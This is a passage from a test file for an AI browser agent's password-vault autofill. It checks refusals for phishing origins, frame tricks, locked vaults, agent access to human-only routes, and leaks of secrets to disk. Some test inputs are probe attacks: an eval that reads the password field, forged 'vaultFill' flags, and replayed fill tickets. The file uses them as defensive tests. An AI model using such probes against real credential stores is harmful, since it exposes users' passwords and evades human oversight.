      ok(trapSync.code === 1 && gateOf(/\[login_form_changed\]/.test(trapSync.err))
        && trapMicro.code === 1 && gateOf(/\[login_form_changed\]/.test(trapMicro.err))
        && trapTimeout.code === 1 && gateOf(/\[login_form_changed\]/.test(trapTimeout.err))
        && trapClear.code === 1 && gateOf(/\[login_form_changed\]/.test(trapClear.err))
        && insertsAfterTrap === insertsBeforeTrap
        && trapVals.decoy_txt === '' && trapCounts.decoy_txt.inputEvents === 0
        && trapVals.trap_sync === '' && trapVals.trap_micro === '' && trapVals.trap_timeout === '' && trapVals.trap_clear === '',
        'L5 + RULING 5a: sync, queueMicrotask, and setTimeout(0) focus steals to <input type="text"> decoy all refuse login_form_changed with 0 Input.insertText calls and 0 decoy chars/events',
        { insertsBeforeTrap, insertsAfterTrap, trapVals, decoyEvents: trapCounts.decoy_txt });

      // Ruling 5b: Frame & unmasked input & origin refusals
      const fRef = await runCli(['fill', '@e7', '--vault', 'shop.example.test#alice/password']);
      const fSelChild = await runCli(['fill', '#sub_pw', '--vault', 'shop.example.test#alice/password']);
      const fSelTag = await runCli(['fill', '#frame_el', '--vault', 'shop.example.test#alice/password']);
      const badMask = await runCli(['fill', '@e4', '--vault', 'shop.example.test#alice/password']);
      // B-5f2e (主开发 r5720 / r5723; r5653 law 9 — the law moved, restated here): a field in a child frame by its REF takes THE FRAME's
      // OWN ROAD — judged by that frame's own origin (here embed.example.test, another site than the login's shop.example.test): refused
      // login_phishing, nothing typed. A CSS selector into a frame and an <iframe> element stay login_in_frame
      ok(fRef.code === 1 && gateOf(/\[login_phishing\]/.test(fRef.err)) && gateOf(/the frame the field sits in is on https:\/\/embed\.example\.test/.test(fRef.err)) && fk.readDomValues(tid).sub_pw === ''
        && fSelChild.code === 1 && gateOf(/\[login_in_frame\]/.test(fSelChild.err))
        && fSelTag.code === 1 && gateOf(/\[login_in_frame\]/.test(fSelTag.err))
        && badMask.code === 1 && gateOf(/\[login_bad_field\]/.test(badMask.err)) && fk.readDomValues(tid).plain === '',
        'RULING 5b + B-5f2e: a child frame of another site by @ref => login_phishing by THE FRAME\'s own origin (nothing typed); child-frame CSS selector, <iframe> element => login_in_frame; <input type="text"> => login_bad_field',
        { fRef: fRef.err.trim(), fSelChild: fSelChild.err.trim(), fSelTag: fSelTag.err.trim(), badMask: badMask.err.trim() });

      // L4: Two same-origin tabs A & B — `@ref` from tab A's superseded snapshot NEVER falls back to tab A when tab B is active!
      const tidB = fk.addTarget('https://shop.example.test/search');
      for (let i = 0; i < 30 && !fk.calls().some((c) => c.method === 'Target.attachToTarget' || c.tab === tidB); i++) {
        await new Promise((r) => setTimeout(r, 10));
      }
      fk.setDom(tid, { url: 'https://shop.example.test/login', elements: [{ id: 'u', tag: 'input', type: 'email', name: 'Email' }, { id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
      fk.setDom(tidB, { url: 'https://shop.example.test/search', elements: [{ id: 'q', tag: 'input', type: 'text', name: 'Search' }] });
      watch.noteActiveTab({ profileId: PID, browserKey: KEY }, tid);
      await watch.noteSnapshot({ profileId: PID, browserKey: KEY }, '- textbox "Email" [ref=e1]\n- textbox "Password" [ref=e2]');
      watch.noteActiveTab({ profileId: PID, browserKey: KEY }, tidB);
      await watch.noteSnapshot({ profileId: PID, browserKey: KEY }, '- textbox "Search" [ref=e1]');
      const insBeforeL4 = fk.calls().filter((c) => c.method === 'Input.insertText').length;
      const crossTabPw = await runCli(['fill', '@e2', '--vault', 'shop.example.test#alice/password']);
      const crossTabUser = await runCli(['fill', '@e2', '--vault', 'shop.example.test#alice/user']);
      const insAfterL4 = fk.calls().filter((c) => c.method === 'Input.insertText').length;
      ok(crossTabPw.code === 1 && gateOf(/\[target_not_found\]/.test(crossTabPw.err))
        && crossTabUser.code === 1 && gateOf(/\[target_not_found\]/.test(crossTabUser.err))
        && insAfterL4 === insBeforeL4 && fk.readDomValues(tid).pw === '' && fk.readDomValues(tid).u === '',
        'L4: `@ref` absent from active tab B refuses [target_not_found] with 0 Input.insertText calls and never types into background tab A',
        { pwErr: crossTabPw.err.trim(), userErr: crossTabUser.err.trim(), tabAVals: fk.readDomValues(tid) });
      watch.noteActiveTab({ profileId: PID, browserKey: KEY }, tid);

      fk.setDom(tid, { url: 'https://shop.example.test/login', origin: 'https://evil.example.test', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
      const phishDom = await runCli(['fill', '#pw', '--vault', 'shop.example.test#alice/password']);
      ok(phishDom.code === 1 && verdictOf(/\[login_phishing\]/.test(phishDom.err)), 'browser-vs-DOM origin mismatch refused login_phishing');

      // M1: Locked vault on wrong-origin tab refuses 423 vault_locked BEFORE any CDP call (both CLI and HTTP); bad_request => 400!
      fk.setDom(tid, { url: 'https://evil.example.test/phish', elements: [{ id: 'npw', tag: 'input', type: 'password', name: 'Password' }] });
      eng.lock();
      const cdpMarkLocked = fk.mark();
      const lockedCli = await runCli(['fill', '#npw', '--vault', 'shop.example.test#alice/password']);
      const lockedHttp = await reqJson('POST', '/api/agent/browser/fill-vault', { profile: PID, target: '#npw', spec: 'shop.example.test#alice/password' }, agentHdr);
      const lockedWatch = await watch.fillVaultField({ profileId: PID, browserKey: KEY }, { target: '#npw', spec: 'shop.example.test#alice/password', facts: { conversationKeys: [CID] } });
      const cdpCallsWhileLocked = fk.calls().filter((c) => c.seq > cdpMarkLocked);
      ok(lockedCli.code === 1 && gateOf(/\[vault_locked\]/.test(lockedCli.err))
        && lockedHttp.status === 423 && lockedHttp.json?.code === 'vault_locked'
        && lockedWatch.code === 'vault_locked'
        && cdpCallsWhileLocked.length === 0,
        'M1: locked vault on wrong-origin tab refuses 423 [vault_locked] across CLI, HTTP, and watch with ZERO CDP calls',
        { cliErr: lockedCli.err.trim(), httpStatus: lockedHttp.status, cdpCalls: cdpCallsWhileLocked });
      await eng.unlock(VPW);

      const cdpMarkBad = fk.mark();
      const badGenUser = await reqJson('POST', '/api/agent/browser/fill-vault', { profile: PID, target: '#npw', spec: 'shop.example.test#alice/user', generate: true }, agentHdr);
      const badNewNoGen = await reqJson('POST', '/api/agent/browser/fill-vault', { profile: PID, target: '#npw', spec: 'new:shop.example.test#x/password', generate: false }, agentHdr);
      const badUnknownField = await reqJson('POST', '/api/agent/browser/fill-vault', { profile: PID, target: '#npw', spec: 'shop.example.test#alice/secret' }, agentHdr);
      ok(badGenUser.status === 400 && badGenUser.json?.code === 'bad_request'
        && badNewNoGen.status === 400 && badNewNoGen.json?.code === 'bad_request'
        && badUnknownField.status === 400 && badUnknownField.json?.code === 'bad_request'
        && fk.calls().filter((c) => c.seq > cdpMarkBad).length === 0,
        'M1 / Minor: invalid fill-vault spec shapes (--generate on /user, new: without --generate, unknown field) return HTTP 400 bad_request with 0 CDP calls',
        { badGenUser: badGenUser.status, badNewNoGen: badNewNoGen.status, badUnknownField: badUnknownField.status });

      fk.setDom(tid, {
        url: 'https://shop.example.test/register',
        elements: [
          { id: 'npw', tag: 'input', type: 'password', name: 'New password' },
          { id: 'cpw', tag: 'input', type: 'password', name: 'Confirm password' },
          { id: 'opw', tag: 'input', type: 'password', name: 'Old password' },
        ],
      });

      // Ruling 1 & 5 + L2: `new:<site>#bob/password --generate` + Vault window `{ name, rev: entry.rev }` Confirm & Discard at `rev >= 2`
      const genReg = await runCli(['fill', '#npw', '--vault', 'new:shop.example.test#bob/password', '--generate']);
      const bobName = BL.entryName('https://shop.example.test', 'bob');
      const bobRec1 = BL.recordOf(eng.secretGet(bobName).value.toString('utf8'));
      const PW_BOB_1 = bobRec1?.pending?.password || '';
      const openPendingCards1 = [...fyItems.values()].filter((x) => x.status === 'open' && x.action?.type === 'save-login' && x.action?.pending === 'register');
      ok(genReg.code === 0 && PW_BOB_1.length === 24 && bobRec1?.current === null && bobRec1?.pending?.kind === 'register'
        && fk.readDomValues(tid).npw === PW_BOB_1 && !genReg.out.includes(PW_BOB_1) && openPendingCards1.length === 1,
        'RULING 1 & 5: `new:... --generate` seals 24-char pending:"register" before typing, types into #npw, and files ONE For-you Confirm/Discard card',
        { len: PW_BOB_1.length, cards: openPendingCards1.length });

      // Unconfirmed register: `/password` resolves to `pending` so confirm-password / first sign-in works!
      const fillConfirmBox = await runCli(['fill', '#cpw', '--vault', 'shop.example.test#bob/password']);
      const dupGen = await runCli(['fill', '#cpw', '--vault', 'shop.example.test#bob/password', '--generate']);
      ok(fillConfirmBox.code === 0 && fk.readDomValues(tid).cpw === PW_BOB_1 && dupGen.code === 1 && verdictOf(/\[login_pending_exists\]/.test(dupGen.err)),
        'RULING 1: while current===null, `/password` resolves to pending; second `--generate` refuses login_pending_exists');

      // Agent bearer CANNOT call human confirm/discard routes!
      const agConfirm = await reqJson('POST', '/api/vault/web-logins/confirm', { name: bobName }, agentHdr);
      const agDiscard = await reqJson('POST', '/api/vault/web-logins/discard', { name: bobName }, agentHdr);
      ok(agConfirm.status === 403 && agDiscard.status === 403,
        'RULING 1: the confirm/discard route refuses an agent bearer (403 human_only)', { agConfirm: agConfirm.status, agDiscard: agDiscard.status });

      // Human owner confirms via Vault window payload (`GET /api/vault/web-logins` -> `{ name, rev: entry.rev }`)
      const winList1 = await reqJson('GET', '/api/vault/web-logins', undefined, ownerHdr);
      const winRead1 = await reqJson('POST', '/api/vault/web-logins/read', undefined, ownerHdr), agRead1 = await reqJson('POST', '/api/vault/web-logins/read', undefined, { ...ownerHdr, ...agentHdr });
      ok(winRead1.status === 200 && JSON.stringify(winRead1.json?.entries) === JSON.stringify(winList1.json?.entries) && agRead1.status === 403, 'row B-fa62: the page\'s own road, POST …/read, has the same list; an agent bearer is refused there', { read: winRead1.status, agent: agRead1.status });
      const bobWin1 = (winList1.json?.entries || []).find((e) => e.name === bobName);
      const ownConfirm1 = await reqJson('POST', '/api/vault/web-logins/confirm', { name: bobName, ...(bobWin1?.rev != null ? { rev: bobWin1.rev } : {}) }, ownerHdr);
      const bobRec2 = BL.recordOf(eng.secretGet(bobName).value.toString('utf8'));
      ok(ownConfirm1.status === 200 && bobRec2.current?.password === PW_BOB_1 && bobRec2.pending === null && openPendingCards1[0].status === 'done',
        'RULING 1: owner Confirm promotes pending -> current and resolves the For-you card');

      // Password change `--generate` -> `pending: 'change'` at `rev === 3` (`rev >= 2`); `/password` resolves to `current` (`PW_BOB_1`), `/pending` to `PW_BOB_2`
      const genChg1 = await runCli(['fill', '#npw', '--vault', 'shop.example.test#bob/password', '--generate']);
      const bobRec3 = BL.recordOf(eng.secretGet(bobName).value.toString('utf8'));
      const PW_BOB_2 = bobRec3?.pending?.password || '';
      const fillCurWhilePending = await runCli(['fill', '#opw', '--vault', 'shop.example.test#bob/password']);
      const fillPendSlot = await runCli(['fill', '#cpw', '--vault', 'shop.example.test#bob/pending']);
      ok(genChg1.code === 0 && PW_BOB_2.length === 24 && PW_BOB_2 !== PW_BOB_1
        && fillCurWhilePending.code === 0 && fk.readDomValues(tid).opw === PW_BOB_1
        && fillPendSlot.code === 0 && fk.readDomValues(tid).cpw === PW_BOB_2,
        'RULING 1: during unconfirmed change, `/password` fills current and `/pending` fills candidate');

      // 7-day one-time reminder check through logins.maybeRemindPending
      clock += 6 * DAY;
      const rem6 = logins.maybeRemindPending(PID);
      clock += 2 * DAY; // +8d total
      const rem8 = logins.maybeRemindPending(PID);
      clock += 30 * DAY; // +38d total — still NOT auto-promoted and NO second reminder!
      const rem38 = logins.maybeRemindPending(PID);
      const bobAfter38d = BL.recordOf(eng.secretGet(bobName).value.toString('utf8'));
      ok(rem6 === 0 && rem8 === 1 && rem38 === 0 && bobAfter38d?.current?.password === PW_BOB_1 && bobAfter38d?.pending?.password === PW_BOB_2,
        'RULING 1: maybeRemindPending fires 0 times at +6d, ONCE at +8d, 0 times at +38d, and never promotes pending by clock',
        { rem6, rem8, rem38 });

      // L2: Vault window Discard on change (`rev >= 2`) using exact `{ name, rev: entry.rev }` from `GET /api/vault/web-logins`!
      const winListChg = await reqJson('GET', '/api/vault/web-logins', undefined, ownerHdr);
      const bobWinChg = (winListChg.json?.entries || []).find((e) => e.name === bobName);
      const ownDiscard = await reqJson('POST', '/api/vault/web-logins/discard', { name: bobName, ...(bobWinChg?.rev != null ? { rev: bobWinChg.rev } : {}) }, ownerHdr);
      const bobAfterDisc = BL.recordOf(eng.secretGet(bobName).value.toString('utf8'));
      ok(bobWinChg?.rev === bobAfter38d?.rev && (bobWinChg?.rev ?? 0) >= 2 && ownDiscard.status === 200 && bobAfterDisc?.current?.password === PW_BOB_1 && bobAfterDisc?.pending === null,
        'L2 + RULING 1: GET /api/vault/web-logins exposes rev>=2 on change pending, and Vault-window Discard ({name, rev}) clears pending without card_changed',
        { listRev: bobWinChg?.rev, sealedRev: bobAfter38d?.rev, status: ownDiscard.status });

      // L2: Second `--generate` change (`rev >= 4`), confirmed via Vault-window `{ name, rev: entry.rev }`, rotates `previous`!
      await runCli(['fill', '#npw', '--vault', 'shop.example.test#bob/password', '--generate']);
      const bobPend3 = BL.recordOf(eng.secretGet(bobName).value.toString('utf8'));
      const PW_BOB_3 = bobPend3?.pending?.password || '';
      const winListChg2 = await reqJson('GET', '/api/vault/web-logins', undefined, ownerHdr);
      const bobWinChg2 = (winListChg2.json?.entries || []).find((e) => e.name === bobName);
      const winConfirmChg = await reqJson('POST', '/api/vault/web-logins/confirm', { name: bobName, ...(bobWinChg2?.rev != null ? { rev: bobWinChg2.rev } : {}) }, ownerHdr);
      const fillPrev = await runCli(['fill', '#opw', '--vault', 'shop.example.test#bob/previous']);
      ok(bobWinChg2?.rev === bobPend3?.rev && (bobWinChg2?.rev ?? 0) >= 4 && winConfirmChg.status === 200 && winConfirmChg.json?.confirmed === true
        && fillPrev.code === 0 && fk.readDomValues(tid).opw === PW_BOB_1,
        'L2 + RULING 1: Vault-window Confirm ({name, rev}) on rev>=2 change promotes candidate -> current and rotates old current -> `/previous`');

      // L2: Re-registration after loginRevFloor rise (`rev >= 2`) confirmed via Vault-window `{ name, rev: entry.rev }` + For-you card Confirm leg!
      const reregName = BL.entryName('https://shop.example.test', 'rereg');
      await runCli(['fill', '#npw', '--vault', 'new:shop.example.test#rereg/password', '--generate']);
      const PW_REREG_1 = BL.recordOf(eng.secretGet(reregName).value.toString('utf8'))?.pending?.password || '';
      const winRereg1 = (await reqJson('GET', '/api/vault/web-logins', undefined, ownerHdr)).json?.entries?.find((e) => e.name === reregName);
      const discRereg1 = await reqJson('POST', '/api/vault/web-logins/discard', { name: reregName, rev: winRereg1?.rev }, ownerHdr);
      await runCli(['fill', '#npw', '--vault', 'new:shop.example.test#rereg/password', '--generate']);
      const reregRec2 = BL.recordOf(eng.secretGet(reregName).value.toString('utf8'));
      const PW_REREG_2 = reregRec2?.pending?.password || '';
      const winRereg2 = (await reqJson('GET', '/api/vault/web-logins', undefined, ownerHdr)).json?.entries?.find((e) => e.name === reregName);
      const confRereg2 = await reqJson('POST', '/api/vault/web-logins/confirm', { name: reregName, rev: winRereg2?.rev }, ownerHdr);
      ok(discRereg1.status === 200 && winRereg2?.rev === reregRec2?.rev && (winRereg2?.rev ?? 0) >= 2 && confRereg2.status === 200,
        'L2: re-registration after floor rise (rev>=2) exposes exact rev in /api/vault/web-logins and confirms cleanly via Vault-window {name, rev}',
        { reregRev: winRereg2?.rev, confStatus: confRereg2.status });

      // L3: End-to-end custom-kernel owner takeover `VibeSpace.credentialSubmitted` (`usernameHint` -> `offerOwnerSaveCard`) + malformed drop notice!
      const PW_TAKEOVER = 'HumanTyped!' + crypto.randomBytes(5).toString('hex');
      isTakeover = true;
      const cardsBeforeL3 = [...fyItems.values()].filter((x) => x.status === 'open' && x.action?.type === 'save-login' && !x.action?.pending).length;
      fk.submitCredentialForm({ targetId: tid, origin: 'https://shop.example.test', usernameHint: 'human1', password: PW_TAKEOVER, outcome: 'navigated' });
      for (let i = 0; i < 30 && [...fyItems.values()].filter((x) => x.status === 'open' && x.action?.type === 'save-login' && !x.action?.pending).length === cardsBeforeL3; i++) {
        await new Promise((r) => setTimeout(r, 10));
      }
      const tkCardItem = [...fyItems.values()].find((x) => x.status === 'open' && x.action?.type === 'save-login' && !x.action?.pending);
      const tkCard = tkCardItem ? logins.cardOf(tkCardItem.action.id) : null;

      // Missing `usernameHint` during takeover -> journal log + `takeover-save-dropped` For-you notice (never silent!)
      fk.submitCredentialForm({ targetId: tid, origin: 'https://shop.example.test', usernameHint: '', password: PW_TAKEOVER, outcome: 'navigated' });
      for (let i = 0; i < 30 && ![...fyItems.values()].some((x) => x.kind === 'notice' && /was not offered to the vault/.test(x.text || '')); i++) {
        await new Promise((r) => setTimeout(r, 10));
      }
      isTakeover = false;
      const dropNotices = [...fyItems.values()].filter((x) => x.kind === 'notice' && /was not offered to the vault/.test(x.text || ''));
      ok(Boolean(tkCard) && dropNotices.length === 1 && verdictOf(hubLogs.some((l) => /save-login card refused|takeover save-login card not offered/.test(l))),
        'L3: kernel credentialSubmitted(usernameHint) during owner takeover files save-login For-you card; missing usernameHint logs warning and files 1 takeover-save-dropped notice',
        { hasCard: Boolean(tkCard), dropNotices: dropNotices.length });

      if (tkCard) {
        const agCardTry = await reqJson('POST', `/api/browser/logins/cards/${tkCard.id}/approve`, { shown: tkCard.shown }, agentHdr);
        ok(agCardTry.status === 403 && agCardTry.json?.code === 'agent_forbidden', 'the save-login card route refuses an agent bearer (403 agent_forbidden)');
        const staleCardTry = await reqJson('POST', `/api/browser/logins/cards/${tkCard.id}/approve`, { shown: '0000000000000000' }, ownerHdr);
        ok(staleCardTry.status === 409 && staleCardTry.json?.code === 'card_changed' && !eng.hasEntry(BL.entryName('https://shop.example.test', 'human1')),
          'a card answered with another digest is refused card_changed and saves nothing');
        const okCardTry = await reqJson('POST', `/api/browser/logins/cards/${tkCard.id}/approve`, { shown: tkCard.shown }, ownerHdr);
        ok(okCardTry.status === 200 && okCardTry.json?.saved === true && verdictOf(eng.hasEntry(BL.entryName('https://shop.example.test', 'human1'))),
          'owner answering takeover save-login card with matching digest seals login');
      }

      // Locked-boot `answerCard` => `vault_locked`
      await fk.simulateSubmitRequest({ targetId: tid, url: 'https://shop.example.test/api/noop', postData: 'x=1', finish: true });
      await runCli(['fill', '#npw', '--vault', 'shop.example.test#alice/password']);
      watch.shutdown();
      eng.lock();
      const loginsLockedBoot = Lm.create({ vault: eng, grants: () => grants, forYou, now: () => clock, log: () => {} });
      const lockedCardAns = loginsLockedBoot.answerCard('sl-deadbeef', { approve: true, shown: '0123456789abcdef', who: 'owner' });
      ok(!lockedCardAns.ok && lockedCardAns.code === 'vault_locked',
        'after locked hub restart, answering a pending/save-login card returns vault_locked (never card_gone)', lockedCardAns);
      await eng.unlock(VPW);

      // Ruling 5c / RULE 5′: 51+ needle byte scan across entire data/ tree
      const allSecrets = [VPW, PW_ALICE, PW_BOB_1, PW_BOB_2, PW_BOB_3, PW_REREG_1, PW_REREG_2, PW_TAKEOVER];
      const diskHits = [];
      for (const f of walkFiles(DATA)) {
        const raw = fs.readFileSync(f, 'utf8');
        const rel = path.relative(DATA, f);
        for (const s of allSecrets) {
          for (const ndl of secretNeedles(s)) {
            if (raw.includes(ndl)) diskHits.push(`${rel}:${ndl.slice(0, 12)}`);
          }
        }
      }
      ok(diskHits.length === 0, `RULING 5c / RULE 5′: zero raw/encoded/sha256/sha1/sha512 secret traces across ${walkFiles(DATA).length} files in data/ (${allSecrets.length * 17} needles)`, diskHits);

      // ── r24/r25 FAST LEGS: m3 (parallel verbRunning via server ticket), A2 (forged vaultFill/fillTicket), m4, m1, N4 ──
      // m3: parallel verbRunning counter stays balanced (`started: true` on server-ticketed `/resolve` pairs 1-to-1 with `/audit` `ended: true`)
      {
        while (watch.verbRunning(KEY)) watch.verbEnded(KEY, { profileId: PID });
        const idleBefore = watch.verbRunning(KEY);
        const resWait = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['wait', '5000'], wrapper: true }, agentHdr);
        const runningBeforeFill = watch.verbRunning(KEY);
        const prepVf = await reqJson('POST', '/api/agent/browser/fill-vault', { prepare: true, handle: 'shop', target: '#npw', spec: 'shop.example.test#alice/password' }, agentHdr);
        const resVf = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['fill', '#npw', '--vault', 'shop.example.test#alice/password'], wrapper: true, fillTicket: prepVf.json?.fillTicket }, agentHdr);
        const audVf = await reqJson('POST', '/api/agent/browser/audit', { profile: PID, verb: 'fill', ok: true, since: resVf.json?.at || 1 }, agentHdr);
        const runningAfterFill = watch.verbRunning(KEY);
        const audWait = await reqJson('POST', '/api/agent/browser/audit', { profile: PID, verb: 'wait', ok: true, since: resWait.json?.at || 1 }, agentHdr);
        const runningAfterWait = watch.verbRunning(KEY);
        ok(idleBefore === false && resWait.status === 200 && prepVf.status === 200 && resVf.status === 200 && !('cdpUrl' in (resVf.json || {}))
          && runningBeforeFill === true && audVf.status === 200 && runningAfterFill === true && audWait.status === 200 && runningAfterWait === false,
          'm3 + A2: parallel verb stays verbRunning()===true after server-ticketed fill --vault /resolve (no cdpUrl) + /audit, then drops to false when parallel verb finishes',
          { idleBefore, runningBeforeFill, runningAfterFill, runningAfterWait, vfKeys: Object.keys(resVf.json || {}) });
      }

      // A2: Request-body flags (`vaultFill: true`, forged `fillTicket`, or a real `fillTicket` replayed on another argv) NEVER bypass `liveFillRefusal`, `scrubOutput`, or `checkActiveTabFence`!
      {
        // Note: `#npw` currently holds `PW_ALICE` on `tid` (`https://shop.example.test/login` — let's make sure a live fill is armed on `tid`)
        fk.setDom(tid, { url: 'https://shop.example.test/login', elements: [{ id: 'npw', tag: 'input', type: 'password', name: 'Password' }] });
        await watch.arm(PID);
        const fillLive = await runCli(['fill', '#npw', '--vault', 'shop.example.test#alice/password']);
        const fgEval = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['eval', 'document.querySelector("#npw").value'], wrapper: true, vaultFill: true }, agentHdr);
        const fgGet = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['get', 'value', '#npw'], wrapper: true, vaultFill: true }, agentHdr);
        const fgSnap = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['snapshot'], wrapper: true, vaultFill: true }, agentHdr);
        const fgShot = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['screenshot'], wrapper: true, vaultFill: true }, agentHdr);
        const realPrep = await reqJson('POST', '/api/agent/browser/fill-vault', { prepare: true, handle: 'shop', target: '#npw', spec: 'shop.example.test#alice/password' }, agentHdr);
        const swapEval = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['eval', 'document.querySelector("#npw").value'], wrapper: true, fillTicket: realPrep.json?.fillTicket }, agentHdr);
        const realPrepArgv = await reqJson('POST', '/api/agent/browser/fill-vault', { prepare: true, handle: 'shop', target: '#npw', spec: 'shop.example.test#alice/password' }, agentHdr);
        const swapClick = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['click', '#other'], wrapper: true, fillTicket: realPrepArgv.json?.fillTicket }, agentHdr);
        const realPrepConsume = await reqJson('POST', '/api/agent/browser/fill-vault', { prepare: true, handle: 'shop', target: '#npw', spec: 'shop.example.test#alice/password' }, agentHdr);
        const validFill = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['fill', '#npw', '--vault', 'shop.example.test#alice/password'], wrapper: true, fillTicket: realPrepConsume.json?.fillTicket }, agentHdr);
        const replayFill = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['fill', '#npw', '--vault', 'shop.example.test#alice/password'], wrapper: true, fillTicket: realPrepConsume.json?.fillTicket }, agentHdr);
        const clickWithForgedFlag = await reqJson('POST', '/api/agent/browser/resolve', { handle: 'shop', argv: ['click', '#npw'], wrapper: true, vaultFill: true }, agentHdr);
        await reqJson('POST', '/api/agent/browser/audit', { profile: PID, verb: 'click', ok: true, since: swapClick.json?.at || 1 }, agentHdr);
        await reqJson('POST', '/api/agent/browser/audit', { profile: PID, verb: 'fill', ok: true, since: validFill.json?.at || 1 }, agentHdr);
        await reqJson('POST', '/api/agent/browser/audit', { profile: PID, verb: 'fill', ok: true, since: replayFill.json?.at || 1 }, agentHdr);
        await reqJson('POST', '/api/agent/browser/audit', { profile: PID, verb: 'click', ok: true, since: clickWithForgedFlag.json?.at || 1 }, agentHdr);
        ok(fillLive.code === 0
          && fgEval.status === 409 && fgEval.json?.code === 'login_fill_live'
          && fgGet.status === 409 && fgGet.json?.code === 'login_fill_live'
          && fgSnap.status === 409 && fgSnap.json?.code === 'login_fill_live'
          && fgShot.status === 409 && fgShot.json?.code === 'login_fill_live'
          && swapEval.status === 409 && swapEval.json?.code === 'login_fill_live'
          && swapClick.status === 200 && Boolean(swapClick.json?.socketDir)
          && validFill.status === 200 && !('socketDir' in (validFill.json || {})) && !('cdpUrl' in (validFill.json || {}))
          && replayFill.status === 200 && Boolean(replayFill.json?.socketDir)
          && clickWithForgedFlag.status === 200 && clickWithForgedFlag.json?.scrubOutput === true,
          'A2 + r26: forged vaultFill:true and argv-swapped fillTicket on eval/get/snapshot/screenshot return 409; argv-swapped fillTicket on click is NOT accepted as server fill (retains socketDir); matching fill consumes ticket once; scrubOutput stays true',
          { fgEval: fgEval.status, swapEval: swapEval.status, swapClickSocketDir: Boolean(swapClick.json?.socketDir), validNoSocketDir: !('socketDir' in (validFill.json || {})), replaySocketDir: Boolean(replayFill.json?.socketDir), scrubOutput: clickWithForgedFlag.json?.scrubOutput });
      }

      // m4 route precheck (`tabOrigin: ''` -> `http://localhost:<port>` entry resolved with 0 false `login_no_entry` or `login_bad_origin`)
      {
        const lhPort = await deadPort();
        const lhOrigin = `http://localhost:${lhPort}`;
        logins.addOwn({ origin: lhOrigin, username: 'localdev', password: 'LocalDev!Password99' }, { who: 'owner' });
        logins.grant(`web-login:${lhOrigin}#localdev`, 'this-account', `session:${CID}`);
        const preLh = watch.precheckVaultFill({
          target: '#pw',
          spec: `localhost:${lhPort}#localdev/password`,
          facts: { conversationKeys: [CID] },
          profileId: PID,
        });
        ok(Boolean(preLh && preLh.ok && preLh.origin === lhOrigin),
          'm4: precheckVaultFill resolves bare localhost:<port>#user/password against saved http://localhost:<port> entry',
          preLh);
      }

      // m1: custom-kernel `http-auth` surface never promises `fill @ref --vault` or retired `vibespace-browser login`
      {
        const SF = require(path.join(REPO, 'src/browser-surfaces.js'));
        const manualTxt = fs.readFileSync(path.join(REPO, 'docs/agent/browser-manual.md'), 'utf8');
        const httpSurf = fk.openSurface({
          targetId: tid,
          kind: 'http-auth',
          origin: 'https://shop.example.test',
          title: 'Sign in',
          fields: [{ fieldId: 'u', type: 'text', label: 'Username', required: true }, { fieldId: 'p', type: 'password', label: 'Password', required: true }],
          answers: [{ id: 'sign-in', label: 'Sign in', kind: 'credential' }, { id: 'cancel', label: 'Cancel', kind: 'dismiss' }],
        });
        await new Promise((r) => setTimeout(r, 20));
        const stood = watch.surfacesIn(PID)?.find((s) => s.id === httpSurf.surfaceId) || null;
        const stxt = stood ? SF.surfaceText(stood, { now: clock }) : '';
        fk.closeSurface(httpSurf.surfaceId, { how: 'dismissed', by: 'page' });
        const httpManualLine = manualTxt.split('\n').find((l) => l.includes('**An HTTP sign-in**')) || '';
        ok(Boolean(stood && !stood.logins && !/fill @ref --vault/.test(stxt) && /Only the user can pick/.test(stxt))
          && !/vibespace-browser login\b/.test(httpManualLine) && verdictOf(/only the user can answer it/i.test(httpManualLine)),
          'm1: custom-kernel http-auth surface and browser-manual never promise fill --vault or retired login, directing agent to user / cancel',
          { stoodLogins: stood?.logins, stxt, httpManualLine });
      }

      // N4: PURE + fake-kernel scan-limit fail-closed matrix (all 7 caps: cross-origin blocked + 1 notice, same-origin allowed)
      if (typeof Dm.inspectRequestBody === 'function' && Dm.SCAN_LIMITS) {
        const sigsN4 = [Dm.credSigOf(PW_ALICE)];
        const capCases = [
          ['string_too_long', 'application/json', JSON.stringify({ pad: 'a'.repeat(Dm.SCAN_LIMITS.maxStringChars + 5) })],
          ['json_too_many_nodes', 'application/json', JSON.stringify(Array.from({ length: Dm.SCAN_LIMITS.maxJsonNodes + 5 }, () => 0))],
          ['nested_json_too_many_nodes', 'application/json', JSON.stringify({ inner: JSON.stringify(Array.from({ length: Dm.SCAN_LIMITS.maxNestedJsonNodes + 5 }, () => 0)) })],
          ['text_too_many_lines', 'text/plain', Array.from({ length: Dm.SCAN_LIMITS.maxTextLines + 5 }, () => 'k=v').join('\n')],
          ['multipart_too_many_parts', 'multipart/form-data; boundary=capBnd', Array.from({ length: Dm.SCAN_LIMITS.maxMultipartParts + 2 }, (_, i) => `--capBnd\r\nContent-Disposition: form-data; name="f${i}"\r\n\r\nv\r\n`).join('') + '--capBnd--\r\n'],
          ['too_many_base64_tokens', 'text/plain', Array.from({ length: Dm.SCAN_LIMITS.maxB64Tokens + 2 }, () => 'YWJjZGVm').join(' ')],
          ['body_too_large', 'text/plain', 'z'.repeat(Dm.SCAN_LIMITS.maxBodyBytes + 16)],
        ];
        const pureBad = [];
        for (const [wantReason, ct, body] of capCases) {
          const ir = Dm.inspectRequestBody(body, sigsN4, ct, { hasPostData: true });
          if (ir.carries !== false || ir.undecodable !== true || ir.reason !== wantReason) {
            pureBad.push({ wantReason, got: ir });
          }
        }
        ok(pureBad.length === 0, 'N4 (PURE): all 7 scan caps return { carries: false, undecodable: true, reason } instead of failing open', pureBad);

        // Drive all 7 scan caps over the live watch (`tid` has `PW_ALICE` live from earlier fill): cross-origin blocked + 1 notice, same-origin continues
        const xoBeforeCaps = [...fyItems.values()].filter((x) => x.kind === 'notice' && /Blocked a cross-origin request/.test(x.text || '')).length;
        const capWireBad = [];
